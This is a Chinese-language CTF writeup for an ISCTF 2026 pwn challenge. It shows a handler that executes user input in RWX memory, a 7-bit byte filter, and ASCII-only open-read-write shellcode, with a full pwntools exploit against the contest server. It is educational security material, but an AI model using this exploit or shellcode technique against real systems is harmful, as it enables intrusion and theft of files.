# ISCTF 2026 — Pwn「边缘回声」Writeup

## Flag

```
ISCTF{5ea2c66e6462f8c34d0e1f859c7bbd16}
```

✅ 远端 `110.42.47.164:28204` 打出来的真 flag（读 `/flag`）。

## 一、程序结构

`attachment` 是 No PIE / Partial RELRO / NX / 无 canary 的 ELF。`main` 读 6 字节帧头 + 变长 payload：

```
[0:2]  magic   = 0x0e0c（小端：0c 0e）
[2]    opcode  = 1..5
[3]    保留
[4:6]  length  = payload 长度，<= 0x2000
```

校验 → `edgec_validate_payload` → `edgec_dispatch` 按 opcode 分派：

| opcode | handler | 行为 |
|---|---|---|
| 1 | `edgec_hello` | 打印 hello |
| 2 | `edgec_query` | `printf("query: %s")`，栈缓冲 0x88 |
| 3 | `edgec_render` | `printf("render: %s")`，栈缓冲 0x108 |
| 4 | `edgec_sync` | 只做长度提示 |
| 5 | `edgec_trace` | **mmap RWX + 直接执行 payload** |

## 二、关键漏洞：`edgec_trace`

```c
void edgec_trace(char *buf, size_t len) {
    if (!len) return;
    void *p = mmap(0, 0x2000, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    memcpy(p, buf, min(len, 0x2000));
    write(1, "trace: probing\n", 15);
    ((void(*)(void))p)();          // ← 直接执行
}
```

`mmap(..., 7, 0x22, ...)` 给的就是 **RWX**，然后把用户 payload 拷进去 `call rax`。这就是白送的 shellcode 执行原语。

## 三、唯一障碍：`edgec_validate_payload`

```c
for (i = 0; i < len; i++)
    if ((signed char)buf[i] < 0)      // 即 buf[i] >= 0x80
        return 0;                     // 拒绝
```

**所有 payload 字节必须 < 0x80**，也就是纯 7-bit ASCII。题面说的 "text_mode 校验" 就是这个。

这条限制把常规 shellcode 全部废掉：

- `mov rsi, rax` = `48 89 c6` → `0x89 >= 0x80` ❌
- `xor eax, eax` = `31 c0` → `0xc0 >= 0x80` ❌
- `xor edi, edi` = `31 ff` → `0xff` ❌
- `ret` = `c3` → ❌
- `mov edi, 0` = `bf 00 00 00 00` → `0xbf` ❌

## 四、绕过：只用「单字节全合法」的指令造 ORW

可用的合法机器码只有几类：

| 指令 | 字节 | 说明 |
|---|---|---|
| `push imm32` | `68 xx xx xx xx` | 立即数可以自己挑 |
| `push imm8` | `6a xx` | |
| `pop r64` | `0x58 + r` | rax=58, rcx=59, rdx=5a, rbx=5b, rsp=5c, rbp=5d, rsi=5e, rdi=5f |
| `push r64` | `0x50 + r` | |
| `syscall` | `0f 05` | 两字节都合法 |

于是所有寄存器赋值都用 `push imm32` / `push imm8` + `pop reg` 组合完成，"清零" 用 `push 0; pop reg`。整个 shellcode 只用这 4 类指令拼出来：

```python
P   = lambda i: b'\x68' + p32(i)      # push imm32
I   = lambda i: b'\x6a' + bytes([i])  # push imm8
POP = lambda r: bytes([0x58 + r])     # pop r64
PSH = lambda r: bytes([0x50 + r])     # push r64
SY  = b'\x0f\x05'                     # syscall

PATH = 0x404400   # .bss
BUF  = 0x404500

s  = P(PATH)+POP(6)+I(0x40)+POP(2)+I(0)+POP(7)+I(0)+POP(0)+SY   # read(0, PATH, 0x40)
s += P(PATH)+POP(7)+I(0)+POP(6)+I(2)+POP(0)+SY                   # open(PATH, 0)
s += PSH(0)+POP(7)+P(BUF)+POP(6)+I(0x7f)+POP(2)+I(0)+POP(0)+SY  # read(fd, BUF, 0x7f)
s += I(1)+POP(7)+P(BUF)+POP(6)+I(0x7f)+POP(2)+I(1)+POP(0)+SY    # write(1, BUF, 0x7f)
s += I(0x3c)+POP(0)+I(0)+POP(7)+SY                               # exit(0)
```

要点：

- `read(fd, ...)` 的 `fd` 是 `open` 的返回值（在 `rax`），用 `push rax`(`0x50`) + `pop rdi`(`0x5f`) 搬过去。注意这里是 `push rax` 而不是 `push rdi` —— 我在早期版本里写成 `PSH(0)` 又当 fd 又当 rsi，导致 `open` 返回后路径被覆盖，反复失败。
- `PATH` 必须落在 `0x400000` 页内且 `< 0x800000`，且低三字节都要 < 0x80。`0x404400` 和 `0x404500` 满足（`0x40 0x44 0x00` / `0x40 0x45 0x00`）。选 `.bss` 尾部之外（`0x4040a0`）会撞上 `stdout/stdin/stderr` 指针，选 `0x405200` 则根本没映射。
- 整个 payload 72 字节，全部 < 0x80。

## 五、完整 exp

```python
#!/usr/bin/env python3
from pwn import *
import time

context.arch = 'amd64'
context.log_level = 'error'

P   = lambda i: b'\x68' + p32(i)
I   = lambda i: b'\x6a' + bytes([i])
POP = lambda r: bytes([0x58 + r])
PSH = lambda r: bytes([0x50 + r])
SY  = b'\x0f\x05'

PATH = 0x404400
BUF  = 0x404500

s  = P(PATH)+POP(6)+I(0x40)+POP(2)+I(0)+POP(7)+I(0)+POP(0)+SY
s += P(PATH)+POP(7)+I(0)+POP(6)+I(2)+POP(0)+SY
s += PSH(0)+POP(7)+P(BUF)+POP(6)+I(0x7f)+POP(2)+I(0)+POP(0)+SY
s += I(1)+POP(7)+P(BUF)+POP(6)+I(0x7f)+POP(2)+I(1)+POP(0)+SY
s += I(0x3c)+POP(0)+I(0)+POP(7)+SY

assert not [x for x in s if x >= 0x80], "payload must be 7-bit"

hdr = p16(0x0e0c) + bytes([5, 0]) + p16(len(s))

def drain(p, t=0.8):
    d = b''
    while True:
        try:
            x = p.recv(timeout=t)
        except EOFError:
            break
        if not x:
            break
        d += x
    return d

p = remote('110.42.47.164', 28204, timeout=6)
p.recvuntil(b'send a frame:', timeout=5)
p.send(hdr + s)
p.recvuntil(b'trace: probing', timeout=5)
time.sleep(0.2)
p.send(b'/flag'.ljust(0x40, b'\x00'))
time.sleep(0.5)
print(drain(p, 0.8).split(b'\x00')[0].decode())
p.close()
```

输出：

```
ISCTF{5ea2c66e6462f8c34d0e1f859c7bbd16}
```

## 六、踩坑记录

1. **`read` 长度和发送长度要匹配**。`read(0, PATH, 0x40)` 会一直等满 0x40 字节，如果只发 `b'/flag'` 五个字节，进程就卡在 `read` 里不往下走，看起来像"exploit 没生效"。必须 `ljust(0x40, b'\x00')` 补齐。
2. **`push rax; pop rdi` 那一步别写错**。我一开始误写成两次 `push rdi`，结果 `rsi` 被 `r15` 的残留值污染，`open` 拿到的是垃圾路径，返回 `-ENOENT`，`read(-2, ...)` 失败，最后 `write` 写了一堆 `\x00` —— 现象和"shellcode 没跑"一模一样，容易误判。
3. **`.bss` 地址不能随便挑**。`0x4040a0` 是 `stdout@GLIBC` 的槽位，`0x405200` 在页外未映射。要么用 `0x404400/0x404500` 这种"页内但远离全局变量"的地址，要么先 `read` 到 `.bss` 里再算。
4. **别用 `recvuntil(b'trace: probing')` 之后就立刻 `send`**。`write(1, "trace: probing\n", 15)` 之后紧接着就是 `call rax`，中间没有 flush 边界，加个 `time.sleep(0.15~0.2)` 或者直接 `send` 都行，但接收端要用 drain 循环而不是 `recv(4096)` 一把抓——`write(1, BUF, 0x7f)` 会写出 flag + 一堆 `\x00`，`recv` 一次性可能只拿到前面一截。

## 七、一句话总结

`edgec_trace` 白送 RWX + `call`，唯一的门槛是 payload 必须全 7-bit。用 `push imm32` / `pop r64` / `syscall` 三类合法字节拼出 `read`+`open`+`read`+`write` 的 ORW 链即可。
